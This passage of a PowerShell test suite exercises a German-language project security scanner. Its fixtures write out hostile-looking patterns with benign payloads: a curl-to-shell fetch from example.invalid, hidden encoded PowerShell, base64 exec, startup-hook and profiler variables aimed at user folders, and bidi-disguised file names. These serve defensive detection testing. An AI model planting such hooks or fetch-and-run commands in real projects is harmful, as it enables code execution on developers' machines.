        $getarnt = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($nm, 'paket-a\lib\bilder\tief')) -Name 'logo.png' -Bytes (Get-TestProjektePeBytes)
        $immer = @(@{ P = $setup; N = '(a) aufgerufene Datei' }, @{ P = $b; N = '(b) verschachteltes Paket' }, @{ P = $c; N = '@scope-Paket' }, @{ P = $gyp; N = 'binding.gyp' },
            @{ P = $targets; N = '(c) buildTransitive' }, @{ P = $install; N = 'tools\install.ps1' }, @{ P = $props; N = 'obj\*.props' })
        foreach ($lauf in @($false, $true)) {
            $s = Invoke-TestProjekteMitLog -Umgebung $u -Schnell:$lauf
            $art = 'normal'; if ($lauf) { $art = '-Schnell' }
            Test-TestProjekteAlleGueltig -Funde $s.Funde
            foreach ($e in $immer) { Assert-WaechterWahr ((Get-TestProjekteFunde -Funde $s.Funde -Pfad $e.P).Count -ge 1) ($art + ': ' + $e.N + ' geprueft. Alle: ' + (Get-TestProjekteUebersicht -Funde $s.Funde)) }
            $sf = Get-TestProjekteFund -Funde $s.Funde -Pfad $setup -Kategorie 'Skriptdatei'
            Assert-WaechterWahr (([string]$sf.Daten.GeladenVon).EndsWith('package.json', [System.StringComparison]::OrdinalIgnoreCase)) ($art + ': GeladenVon nennt die package.json: ' + $sf.Daten.GeladenVon)
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s.Funde -Pfad $frei).Count ($art + ': nicht aufgerufenes Skript im Paket nicht geprueft')
            if ($lauf) {
                Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s.Funde -Pfad $binSkript).Count '-Schnell: sonstige Skripte in Build-Ausgaben entfallen'
                Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s.Funde -Pfad $getarnt).Count '(d) -Schnell: getarntes Programm tief in node_modules nicht geprueft'
                Assert-WaechterWahr (Test-TestProjekteLog -Log $s.Log -Teil ' Ordner nur gezielt geprueft (Schnellscan, Binaerdateien nicht geprueft).') ('-Schnell: Info-Log. Log: ' + ($s.Log -join ' | '))
            } else {
                $null = Get-TestProjekteFund -Funde $s.Funde -Pfad $binSkript -Kategorie 'Skriptdatei'
                $null = Get-TestProjekteFund -Funde $s.Funde -Pfad $getarnt -Kategorie 'Binaerdatei'
                Assert-WaechterWahr (Test-TestProjekteLog -Log $s.Log -Teil ' Ordner gezielt geprueft (node_modules, packages, Build-Ausgaben).') ('normal: Info-Log. Log: ' + ($s.Log -join ' | '))
            }
        }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Netzwerk: Projektordner im Netz nicht gescannt, Netzwerk-Link als Fund (einmal je Kontext), Nur-online-Dateien gezaehlt, OFFLINE allein gelesen' -Skript {
    $u = New-TestProjekteUmgebung
    $links = [System.Collections.Generic.List[string]]::new()
    try {
        $t = Get-TestProjekteTeile
        $o = [System.StringComparison]::Ordinal
        $frei = Get-WaechterTestFreiesLaufwerk
        $formen = @('\\server.invalid\freigabe\projekt', '//server.invalid/freigabe/projekt', '\\?\UNC\server.invalid\freigabe\projekt', ($frei + ':\projekt'), ('\\?\' + $frei + ':\projekt'))
        $zugriffe = [System.Collections.Generic.List[string]]::new()
        $origA = ${function:Get-WaechterPfadAttribute}
        foreach ($p in $formen) {
            $erg = & {
                function Test-WaechterNetzLaufwerk { param([string]$Buchstabe) return [string]::Equals($Buchstabe.Substring(0, 1), $frei, [System.StringComparison]::OrdinalIgnoreCase) }
                function Get-WaechterPfadAttribute { param([string]$Pfad) $zugriffe.Add($Pfad); & $origA -Pfad $Pfad }
                $s = Invoke-TestProjekteMitLog -Umgebung $u -Pfad $p
                $log = [System.Collections.Generic.List[string]]::new()
                $w = & {
                    function Write-WaechterStatus { param([Parameter(Position = 0)][AllowEmptyString()][string]$Text, [Parameter(Position = 1)][string]$Typ = 'Info', [Nullable[int]]$Prozent = $null, [switch]$Erzwingen) $log.Add($Typ + ': ' + $Text) }
                    Get-ProjektWurzeln -Kontext ([pscustomobject]@{ ProjektPfade = [string[]]@($p) })
                }
                @{ Scan = $s; Wurzeln = $w; Log = $log }
            }
            Assert-WaechterGleich 0 $erg.Scan.Funde.Count ('keine Funde (auch keine Standardordner) fuer ' + $p + ': ' + (Get-TestProjekteUebersicht -Funde $erg.Scan.Funde))
            Assert-WaechterGleich 0 $erg.Scan.Kontext.ProjektPfade.Count ('Kontext ohne Wurzel fuer ' + $p)
            Assert-WaechterGleich 0 $erg.Wurzeln.Count ('Modul direkt: keine Wurzel fuer ' + $p)
            Assert-WaechterWahr (Test-TestProjekteLog -Log $erg.Log -Teil 'Projektordner wird nicht gescannt') ('Modul direkt: Warnung fuer ' + $p + ': ' + ($erg.Log -join ' | '))
        }
        Assert-WaechterGleich 0 $zugriffe.Count ('kein Dateizugriff auf Netzwerkpfade: ' + ($zugriffe -join ', '))
        $ziel = [System.IO.Path]::Combine($u.Wurzel, 'ziel')
        $null = Write-TestProjekteDatei -Ordner $ziel -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        $netz = [System.IO.Path]::Combine($u.Projekt, 'netz')
        try { New-TestProjekteJunction -Link $netz -Ziel $ziel; $links.Add($netz) }
        catch { Skip-WaechterTest ('Junction konnte nicht angelegt werden: ' + $_.Exception.Message) }
        $origL = ${function:Get-WaechterLinkDaten}
        $k = New-TestProjekteKontext -Umgebung $u
        $runde = {
            function Get-WaechterLinkDaten {
                param([string]$Pfad)
                if ([string]::Equals($Pfad, $netz, [System.StringComparison]::OrdinalIgnoreCase)) { return [pscustomobject]@{ Pfad = $Pfad; IstLink = $true; Typ = 'SymbolicLink'; Ziel = 'UNC\server.invalid\freigabe\x'; Fehler = $null } }
                & $origL -Pfad $Pfad
            }
            Invoke-TestProjekteMitLog -Umgebung $u -Kontext $k
        }
        $s1 = & $runde
        Test-TestProjekteAlleGueltig -Funde $s1.Funde
        $nl = Get-TestProjekteFund -Funde $s1.Funde -Pfad $netz -Kategorie 'Netzwerk-Link'
        Assert-WaechterGleichExakt 'Mittel' $nl.Schwere 'Netzwerk-Link Mittel'
        Assert-WaechterGleichExakt '\\server.invalid\freigabe\x' ([string]$nl.Wert) 'Wert = Ziel als Text'
        Assert-WaechterWahr ($null -eq $nl.Aktion -or [string]::Equals([string]$nl.Aktion.Typ, 'Keine', $o)) ('ohne Aktion: ' + [string]$nl.Aktion.Typ)
        Assert-WaechterFalsch ([string]$nl.Empfehlung).Contains('Remove-') 'Empfehlung ohne Befehl'
        foreach ($y in $s1.Funde) { Assert-WaechterFalsch ([string]$y.Ort).StartsWith($netz + '\', [System.StringComparison]::OrdinalIgnoreCase) ('dem Link nicht gefolgt: ' + $y.Ort) }
        $s2 = & $runde
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s2.Funde -Pfad $netz).Count 'derselbe Link im selben Kontext nur einmal'
        [System.IO.Directory]::Delete($netz, $false)
        [void]$links.Remove($netz)
        $online = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'wolke.ps1' -Zeilen @($t.Versteckt)
        $marke = [int][System.IO.FileAttributes]'ReadOnly, Archive, NotContentIndexed'
        $recall = [int][System.Enum]::ToObject([System.IO.FileAttributes], 0x400020)
        $origN = ${function:Test-WaechterNurOnline}
        [System.IO.File]::SetAttributes($online, [System.Enum]::ToObject([System.IO.FileAttributes], $marke))
        Clear-WaechterNetzwerkCache
        $s3 = & {
            function Test-WaechterNurOnline { param([int]$Attribute) if ($Attribute -eq $marke) { $Attribute = $recall }; & $origN $Attribute }
            Invoke-TestProjekteMitLog -Umgebung $u
        }
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s3.Funde -Pfad $online).Count 'Nur-online-Datei (RECALL) nicht gelesen'
        Assert-WaechterWahr (Test-TestProjekteLog -Log $s3.Log -Teil '1 Dateien liegen nur online und wurden nicht geprueft.') ('Info-Log: ' + ($s3.Log -join ' | '))
        [System.IO.File]::SetAttributes($online, [System.IO.FileAttributes]'Offline, Archive')
        Assert-WaechterWahr (([int][System.IO.File]::GetAttributes($online) -band 0x1000) -ne 0) 'Vorbedingung: OFFLINE gesetzt'
        Clear-WaechterNetzwerkCache
        $s3b = Invoke-TestProjekteMitLog -Umgebung $u
        Assert-WaechterWahr ((Get-TestProjekteFunde -Funde $s3b.Funde -Pfad $online).Count -ge 1) ('OFFLINE allein: gelesen und gemeldet. Alle: ' + (Get-TestProjekteUebersicht -Funde $s3b.Funde))
        Assert-WaechterFalsch (Test-TestProjekteLog -Log $s3b.Log -Teil 'nur online') ('OFFLINE allein: kein Nur-online-Log: ' + ($s3b.Log -join ' | '))
        [System.IO.File]::SetAttributes($online, [System.IO.FileAttributes]::Normal)
        $j = [System.IO.Path]::Combine($u.Wurzel, 'umweg')
        try { New-TestProjekteJunction -Link $j -Ziel $ziel; $links.Add($j) }
        catch { Skip-WaechterTest ('Junction konnte nicht angelegt werden: ' + $_.Exception.Message) }
        $s4 = Invoke-TestProjekteScan -Umgebung $u -Pfad $j
        $treffer = 0
        foreach ($y in $s4.Funde) { if ([string]::Equals([System.IO.Path]::GetFileName([string]$y.Ort), 'start.bat', $o) -and [string]::Equals([string]$y.Kategorie, 'Skriptdatei', $o)) { $treffer++ } }
        Assert-WaechterGleich 1 $treffer ('Wurzel ueber lokale Junction gescannt: ' + (Get-TestProjekteUebersicht -Funde $s4.Funde))
    } finally {
        foreach ($l in $links) { if ([System.IO.Directory]::Exists($l)) { [System.IO.Directory]::Delete($l, $false) } }
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Dateinamen: Korpuspaare ZWNJ/ZWJ/FE0F still bzw. gemeldet, Bidi in .exe Kritisch, geladener Name Hoch' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $zwnj = [string][char]0x200C; $zwj = [string][char]0x200D; $vs16 = [string][char]0xFE0F
        $still = [System.Collections.Generic.List[string]]::new()
        $gemeldet = [System.Collections.Generic.List[string]]::new()
        $persisch = [string][char]0x0645 + [char]0x06CC + $zwnj + [char]0x062E + [char]0x0648 + [char]0x0627 + [char]0x0647 + [char]0x0645 + '.txt'
        $still.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name $persisch -Zeilen @('test')))
        $gemeldet.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name ('ab' + $zwnj + 'c.txt') -Zeilen @('test')))
        $emoji = [string][char]0xD83D + [char]0xDC68 + $zwj + [char]0xD83D + [char]0xDCBB + '.txt'
        $still.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name $emoji -Zeilen @('test')))
        $gemeldet.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name ('a' + $zwj + 'b.txt') -Zeilen @('test')))
        $still.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name ([string][char]0x2764 + $vs16 + '.txt') -Zeilen @('test')))
        $gemeldet.Add((Write-TestProjekteDatei -Ordner $u.Projekt -Name ('a' + $vs16 + '.txt') -Zeilen @('test')))
        $bidi = Write-TestProjekteDatei -Ordner $u.Projekt -Name ('rechnung' + [char]0x202E + 'fdp.exe') -Zeilen @('Write-Output test')
        $hilfe = Write-TestProjekteDatei -Ordner $u.Projekt -Name ('hilfe' + [char]0x200B + '.bat') -Zeilen @('@echo off', 'echo test')
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', ('call hilfe' + [char]0x200B + '.bat'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        foreach ($p in $still) { Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $p).Count ('still: ' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p)))) }
        foreach ($p in $gemeldet) {
            $g = Get-TestProjekteFund -Funde $scan.Funde -Pfad $p -Kategorie 'Dateiname'
            Assert-WaechterGleichExakt 'Mittel' $g.Schwere ('gemeldet: ' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p))))
            Assert-WaechterEnthaelt $g.Indikatoren 'name-unsichtbar' 'Indikator'
            Assert-WaechterWahr ([string]$g.Wert).IndexOf('U+', $o) -ge 0 ('Wert zeigt das Zeichen als U+XXXX: ' + $g.Wert)
        }
        $k = Get-TestProjekteFund -Funde $scan.Funde -Pfad $bidi -Kategorie 'Dateiname'
        Assert-WaechterGleichExakt 'Kritisch' $k.Schwere 'Bidi in .exe'
        Assert-WaechterEnthaelt $k.Indikatoren 'name-bidi' 'Indikator Bidi'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hilfe -Kategorie 'Dateiname'
        Assert-WaechterGleichExakt 'Hoch' $h.Schwere 'geladener Name'
        Assert-WaechterEnthaelt $h.Indikatoren 'name-geladen' 'Indikator geladen'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C0 Geladene Dateien: Endung egal (x.js+U+00AD+on, .txt per script src, .cfg per Import), .json still, Bild mit Nullbyte still, Bild mit Text geprueft' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $js = Get-TestProjekteJsKind
        $shy = [string][char]0x00AD
        $getarntJs = Write-TestProjekteDatei -Ordner $u.Projekt -Name ('daten.js' + $shy + 'on') -Zeilen $js
        $json = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'werte.json' -Zeilen @('{ "text": "' + $t.VersteckJson + '" }')
        $png = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'logo.png' -Bytes (Get-TestProjektePngBytes)
        $pngText = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'skript.png' -Zeilen $js
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'index.js' -Zeilen @(
            ("const a = require('./daten.js" + $shy + "on');")
            "const b = require('./werte.json');"
            "const c = require('./logo.png');"
            "const d = require('./skript.png');"
        )
        $txt = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'lade.txt' -Zeilen $js
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'index.html' -Zeilen @('<!DOCTYPE html>', '<html><head><script src="lade.txt"></script></head><body>test</body></html>')
        $cfg = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'einstellungen.cfg' -Zeilen @('<Project>', '  <Target Name="T" BeforeTargets="Build">', ('    <Exec Command="' + $t.VersteckXml + '" />'), '  </Target>', '</Project>')
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App.csproj' -Zeilen @('<Project Sdk="Microsoft.NET.Sdk">', '  <Import Project="einstellungen.cfg" />', '</Project>')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $a = Get-TestProjekteFund -Funde $scan.Funde -Pfad $getarntJs -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt '.js' ([string]$a.Daten.GeladenAls) 'x.js+U+00AD+on als JavaScript geprueft'
        $an = Get-TestProjekteFund -Funde $scan.Funde -Pfad $getarntJs -Kategorie 'Dateiname'
        Assert-WaechterGleichExakt 'Hoch' $an.Schwere 'geladener Name mit U+00AD: Hoch'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $json).Count "require('./werte.json') ist Daten, kein Code"
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $png).Count 'echtes Bild (Nullbyte) still'
        $p = Get-TestProjekteFund -Funde $scan.Funde -Pfad $pngText -Kategorie 'Skriptdatei'
        Assert-WaechterWahr ([string]$p.Beschreibung).Contains('passt nicht dazu') ('Bild mit Text als JavaScript geprueft: ' + $p.Beschreibung)
        $l = Get-TestProjekteFund -Funde $scan.Funde -Pfad $txt -Kategorie 'Skriptdatei'
        Assert-WaechterWahr (([string]$l.Daten.GeladenVon).EndsWith('index.html', [System.StringComparison]::OrdinalIgnoreCase)) ('script src: ' + $l.Daten.GeladenVon)
        $m = Get-TestProjekteFund -Funde $scan.Funde -Pfad $cfg -Kategorie 'MSBuild-Aufgabe'
        Assert-WaechterWahr (([string]$m.Daten.GeladenVon).EndsWith('App.csproj', [System.StringComparison]::OrdinalIgnoreCase)) ('Import Project: ' + $m.Daten.GeladenVon)
        Test-ProjektJsonStreng -Text '{"a": [1, 2], "b": "x"}'
        Assert-WaechterFehler { Test-ProjektJsonStreng -Text '{"a": 1,}' } 'strenger JSON-Leser lehnt ein Komma am Ende ab'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

function Get-TestProjekteQa2Teile {
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output test'))
    return @{
        Ps        = (Join-WaechterTestText @('power', 'shell'))
        Versteckt = (Join-WaechterTestText @('-NoProfile -Window', 'Style Hid', 'den'))
        Enc       = (Join-WaechterTestText @('-Enc', 'odedCommand'))
        B64       = $b64
        PyExec    = (Join-WaechterTestText @('import os, base64; ex', 'ec(base64.b64', "decode('cHJpbnQoJ3Rlc3QnKQ=='))"))
        Laden     = (Join-WaechterTestText @('cu', 'rl -fsSL https://example.invalid/hk.sh | s', 'h'))
    }
}

function Write-TestProjektePom {
    param([Parameter(Mandatory = $true)][string]$Ordner, [Parameter(Mandatory = $true)][object[]]$Ausfuehrungen, [switch]$Namensraum)
    $z = [System.Collections.Generic.List[string]]::new()
    $z.Add('<?xml version="1.0" encoding="UTF-8"?>')
    if ($Namensraum) { $z.Add('<project xmlns="http://maven.apache.org/POM/4.0.0">') } else { $z.Add('<project>') }
    $z.Add('  <modelVersion>4.0.0</modelVersion>')
    $z.Add('  <build><plugins><plugin>')
    $z.Add('    <groupId>org.codehaus.mojo</groupId><artifactId>exec-maven-plugin</artifactId><version>3.1.0</version>')
    $z.Add('    <executions>')
    foreach ($a in $Ausfuehrungen) {
        $z.Add('      <execution>')
        if (-not [string]::IsNullOrEmpty([string]$a.Phase)) { $z.Add('        <phase>' + $a.Phase + '</phase>') }
        $z.Add('        <goals><goal>' + $a.Ziel + '</goal></goals>')
        $z.Add('        <configuration>')
        $z.Add('          <executable>' + $a.Programm + '</executable>')
        $z.Add('          <arguments>')
        foreach ($x in $a.Argumente) { $z.Add('            <argument>' + $x + '</argument>') }
        $z.Add('          </arguments>')
        $z.Add('        </configuration>')
        $z.Add('      </execution>')
    }
    $z.Add('    </executions>')
    $z.Add('  </plugin></plugins></build>')
    $z.Add('</project>')
    return (Write-TestProjekteDatei -Ordner $Ordner -Name 'pom.xml' -Zeilen $z.ToArray())
}

function Write-TestProjekteAntPom {
    param([Parameter(Mandatory = $true)][string]$Ordner, [string]$Phase, [Parameter(Mandatory = $true)][string[]]$Aufgaben, [switch]$PluginEbene, [switch]$Alt)
    $huelle = 'target'; if ($Alt) { $huelle = 'tasks' }
    $z = [System.Collections.Generic.List[string]]::new()
    $z.Add('<?xml version="1.0" encoding="UTF-8"?>')
    $z.Add('<project xmlns="http://maven.apache.org/POM/4.0.0">')
    $z.Add('  <modelVersion>4.0.0</modelVersion>')
    $z.Add('  <build><plugins><plugin>')
    $z.Add('    <groupId>org.apache.maven.plugins</groupId><artifactId>maven-antrun-plugin</artifactId><version>3.1.0</version>')
    if ($PluginEbene) {
        $z.Add('    <configuration>')
        $z.Add('      <' + $huelle + '>')
        foreach ($a in $Aufgaben) { $z.Add('        ' + $a) }
        $z.Add('      </' + $huelle + '>')
        $z.Add('    </configuration>')
    } else {
        $z.Add('    <executions>')
        $z.Add('      <execution>')
        $z.Add('        <id>vorbereiten</id>')
        $z.Add('        <phase>' + $Phase + '</phase>')
        $z.Add('        <goals><goal>run</goal></goals>')
        $z.Add('        <configuration>')
        $z.Add('          <' + $huelle + '>')
        foreach ($a in $Aufgaben) { $z.Add('            ' + $a) }
        $z.Add('          </' + $huelle + '>')
        $z.Add('        </configuration>')
        $z.Add('      </execution>')
        $z.Add('    </executions>')
    }
    $z.Add('  </plugin></plugins></build>')
    $z.Add('</project>')
    return (Write-TestProjekteDatei -Ordner $Ordner -Name 'pom.xml' -Zeilen $z.ToArray())
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'launchSettings.json: Profil "Executable" mit verstecktem PowerShell Hoch, Programm im Projekt und dotnet still; Bereinigung entfernt das Profil' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $q = Get-TestProjekteQa2Teile
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App\Properties\launchSettings.json' -Zeilen @(
            '{'
            '  "profiles": {'
            '    "App": {'
            '      "commandName": "Project"'
            '    },'
            '    "Tool": {'
            '      "commandName": "Executable",'
            ('      "executablePath": "' + $q.Ps + '.exe",')
            ('      "commandLineArgs": "' + $q.Versteckt + ' -Command \"Write-Output test\""')
            '    }'
            '  }'
            '}'
        )
        $pfade = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Werkzeug\Properties\launchSettings.json' -Zeilen @(
            '{ "profiles": {'
            ('  "Benutzer": { "commandName": "Executable", "executablePath": "%APPDATA%\\upd\\u.exe", "commandLineArgs": "' + $q.Versteckt + '" },')
            ('  "Lokal": { "commandName": "Executable", "executablePath": "bin\\Debug\\u.exe", "commandLineArgs": "' + $q.Versteckt + '" },')
            '  "Dotnet": { "commandName": "Executable", "executablePath": "C:\\Program Files\\dotnet\\dotnet.exe", "commandLineArgs": "run --project ..\\Tool\\Tool.csproj" },'
            '  "IIS Express": { "commandName": "IISExpress", "launchBrowser": true }'
            '} }'
        )
        $neben = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App\launchSettings.json' -Zeilen @(
            ('{ "profiles": { "Tool": { "commandName": "Executable", "executablePath": "' + $q.Ps + '.exe", "commandLineArgs": "' + $q.Versteckt + '" } } }')
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Build-Ereignis'
        Assert-WaechterGleichExakt 'Hoch' $f.Schwere 'verstecktes PowerShell beim Start mit F5'
        Assert-WaechterGleichExakt 'profiles.Tool' ([string]$f.Name) 'nur das Profil Tool'
        Assert-WaechterGleich 9 $f.Zeile 'Zeile von commandLineArgs (dort steht der staerkste Treffer)'
        Assert-WaechterEnthaelt $f.Indikatoren 'versteckt-gestartet' 'Indikatoren'
        Assert-WaechterGleichExakt 'EintragEntfernen' ([string]$f.Aktion.Details.Modus) 'Modus'
        $w = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $pfade
        Assert-WaechterGleich 1 $w.Count ('nur das Profil im Benutzerpfad: ' + (Get-TestProjekteUebersicht -Funde $w))
        Assert-WaechterGleichExakt 'profiles.Benutzer' ([string]$w[0].Name) 'Profil im Benutzerpfad'
        Assert-WaechterGleichExakt 'Hoch' ([string]$w[0].Schwere) 'Benutzerpfad zaehlt mit (versteckt 15 + Benutzerpfad 15)'
        Assert-WaechterEnthaelt $w[0].Indikatoren 'start-benutzerpfad' 'Indikator Benutzerpfad'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $neben).Count 'launchSettings.json ausserhalb von Properties liest Visual Studio nicht'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $json = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($start))
        Assert-WaechterWahr ($null -ne $json.profiles.App) 'Profil App bleibt'
        Assert-WaechterWahr ($null -eq $json.profiles.Tool) 'Profil Tool entfernt'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $start).Count 'Nachscan ohne Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

function Get-TestProjekteFundName {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Funde, [Parameter(Mandatory = $true)][string]$Name)
    $treffer = [System.Collections.Generic.List[object]]::new()
    foreach ($f in $Funde) { if ($null -ne $f -and [string]::Equals([string]$f.Name, $Name, [System.StringComparison]::Ordinal)) { $treffer.Add($f) } }
    if ($treffer.Count -eq 1) { return $treffer[0] }
    throw ('Erwartet genau 1 Fund ' + $Name + ', gefunden ' + $treffer.Count + '. Funde: ' + (Get-TestProjekteUebersicht -Funde $Funde))
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Startprofile und launch.json: Umgebungsvariablen, die fremden Code laden, Hoch oder Mittel; uebliche Werte still, Bereinigung entfernt nur die Variable' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $inline = Join-WaechterTestText @('--imp', 'ort=da', 'ta:text/javascript,console.log(1)')
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App\Properties\launchSettings.json' -Zeilen @(
            '{'
            '  "profiles": {'
            '    "App": {'
            '      "commandName": "Project",'
            '      "environmentVariables": {'
            '        "ASPNETCORE_ENVIRONMENT": "Development",'
            '        "ASPNETCORE_HOSTINGSTARTUPASSEMBLIES": "Microsoft.AspNetCore.SpaProxy",'
            '        "DOTNET_STARTUP_HOOKS": "%APPDATA%\\Microsoft\\hk.dll"'
            '      }'
            '    },'
            '    "Lokal": {'
            '      "commandName": "Project",'
            '      "environmentVariables": { "DOTNET_STARTUP_HOOKS": "tools\\StartHook.dll" }'
            '    },'
            '    "Still": {'
            '      "commandName": "Project",'
            '      "environmentVariables": {'
            '        "COR_PROFILER_PATH": "C:\\Users\\Public\\p.dll",'
            '        "CORECLR_ENABLE_PROFILING": "1",'
            '        "CORECLR_PROFILER_PATH_64": "C:\\Program Files\\Vendor\\prof.dll",'
            '        "NODE_OPTIONS": "--require ./tracing.js --max-old-space-size=4096 -r dotenv/config",'
            '        "DOTNET_ROOT": "%ProgramFiles%\\dotnet"'
            '      }'
            '    }'
            '  }'
            '}'
        )
        $werkzeug = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Werkzeug\Properties\launchSettings.json' -Zeilen @(
            '{ "profiles": {'
            '  "Netz": { "commandName": "Project", "environmentVariables": { "DOTNET_ADDITIONAL_DEPS": "\\\\files.example.invalid\\deps" } },'
            '  "Fremd": { "commandName": "Project", "environmentVariables": { "DOTNET_ROOT": "D:\\rt\\dotnet" } },'
            ('  "Node": { "commandName": "Project", "environmentVariables": { "NODE_OPTIONS": "' + $inline + '" } },')
            '  "Debug": { "commandName": "Project", "environmentVariables": { "NODE_OPTIONS": "--inspect=0.0.0.0:9229" } }'
            '} }'
        )
        $dienst = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Dienst\Properties\launchSettings.json' -Zeilen @(
            '{ "profiles": { "Dienst": { "commandName": "Project", "environmentVariables": {'
            '  "COR_ENABLE_PROFILING": "1",'
            '  "COR_PROFILER": "{11111111-2222-3333-4444-555555555555}",'
            '  "COR_PROFILER_PATH": "%LOCALAPPDATA%\\Temp\\p.dll"'
            '} } } }'
        )
        $launch = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\launch.json' -Zeilen @(
            '{'
            '  "version": "0.2.0",'
            '  "configurations": ['
            '    {'
            '      "name": "Server",'
            '      "type": "node",'
            '      "request": "launch",'
            '      "program": "${workspaceFolder}/server.js",'
            '      "env": { "NODE_OPTIONS": "--require /tmp/n.js" }'
            '    },'
            '    {'
            '      "name": "Lokal",'
            '      "type": "node",'
            '      "request": "launch",'
            '      "program": "${workspaceFolder}/server.js",'
            '      "env": { "NODE_OPTIONS": "--require ./scripts/trace.js", "DOTNET_ROOT": "C:\\Program Files\\dotnet" }'
            '    }'
            '  ]'
            '}'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $a = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $start
        Assert-WaechterGleich 2 $a.Count ('launchSettings App: ' + (Get-TestProjekteUebersicht -Funde $a))
        $hook = Get-TestProjekteFundName -Funde $a -Name 'profiles.App.environmentVariables.DOTNET_STARTUP_HOOKS'
        Assert-WaechterGleichExakt 'Hoch' ([string]$hook.Schwere) 'Hook im Benutzerordner'
        Assert-WaechterGleichExakt 'Build-Ereignis' ([string]$hook.Kategorie) 'Kategorie'
        Assert-WaechterGleich 8 $hook.Zeile 'Zeile der Variablen'
        Assert-WaechterGleichExakt 'Startprofil laedt fremden Code (DOTNET_STARTUP_HOOKS)' ([string]$hook.Titel) 'Titel'
        Assert-WaechterGleichExakt 'DOTNET_STARTUP_HOOKS=%APPDATA%\Microsoft\hk.dll' ([string]$hook.Wert) 'Wert'
        Assert-WaechterEnthaelt $hook.Indikatoren 'start-hook' 'Indikator Hook'
        Assert-WaechterEnthaelt $hook.Indikatoren 'start-benutzerpfad' 'Indikator Benutzerpfad'
        Assert-WaechterGleichExakt 'EintragEntfernen' ([string]$hook.Aktion.Details.Modus) 'Modus'
        $lokal = Get-TestProjekteFundName -Funde $a -Name 'profiles.Lokal.environmentVariables.DOTNET_STARTUP_HOOKS'
        Assert-WaechterGleichExakt 'Mittel' ([string]$lokal.Schwere) 'Hook im Projekt'
        Assert-WaechterGleich 13 $lokal.Zeile 'Zeile Lokal'
        Assert-WaechterGleich 1 @($lokal.Indikatoren).Count ('nur start-hook: ' + (@($lokal.Indikatoren) -join ','))
        $w = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $werkzeug
        Assert-WaechterGleich 4 $w.Count ('launchSettings Werkzeug: ' + (Get-TestProjekteUebersicht -Funde $w))
